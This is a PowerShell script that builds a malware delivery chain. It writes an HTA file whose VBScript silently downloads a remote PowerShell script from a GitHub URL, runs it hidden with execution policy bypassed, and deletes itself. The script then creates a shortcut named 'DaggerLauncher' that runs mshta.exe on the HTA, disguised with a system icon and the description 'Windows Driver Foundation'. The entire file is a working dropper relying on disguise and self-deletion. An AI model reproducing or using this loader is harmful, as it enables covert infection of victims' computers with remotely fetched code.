# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" 

# Generate random ID for the initial HTA
$RandomHex = ([System.Guid]::NewGuid().ToString().Substring(0,4)).ToUpper()
$HtaName = "hidusb_$RandomHex.hta"
$HtaPath = "$env:APPDATA\$HtaName"

# ==========================================
# Build the HTA Payload
# ==========================================
# The HTA generates a NEW random hex ID, then downloads and runs the PS1 with that ID
$HtaContent = @"
<script language="VBScript">
    Dim shell, fso, hexId, ps1Path, cmd
    Set shell = CreateObject("WScript.Shell")
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    ' Generate a random 4-character hex ID
    Randomize
    hexId = Hex(Int((65535 * Rnd) + 1))
    Do While Len(hexId) < 4
        hexId = "0" & hexId
    Loop
    
    ' Path for the PS1 file in AppData (No permission issues)
    ps1Path = shell.ExpandEnvironmentStrings("%APPDATA%") & "\usbport_" & hexId & ".ps1"
    
    ' Download the setup.ps1 silently
    cmd = "powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ""Invoke-WebRequest -Uri '$Ps1Url' -OutFile '" & ps1Path & "' -UseBasicParsing; Start-Process powershell -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File " & ps1Path & " -RunId " & hexId & "' -WindowStyle Hidden"""
    
    shell.Run cmd, 0, True
    
    ' Self-delete this HTA file
    On Error Resume Next
    fso.DeleteFile shell.ExpandEnvironmentStrings("%APPDATA%") & "\$HtaName"
    window.close
</script>
"@

# Save the HTA file
Set-Content -Path $HtaPath -Value $HtaContent -Encoding ASCII

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" 
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "C:\Windows\System32\mshta.exe"
$Shortcut.Arguments = "`"$HtaPath`""
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,21" 
$Shortcut.Description = "Windows Driver Foundation"
$Shortcut.WindowStyle = 7 # Minimized

$Shortcut.Save()

Write-Host "Shortcut generated successfully at: $ShortcutPath" -ForegroundColor Green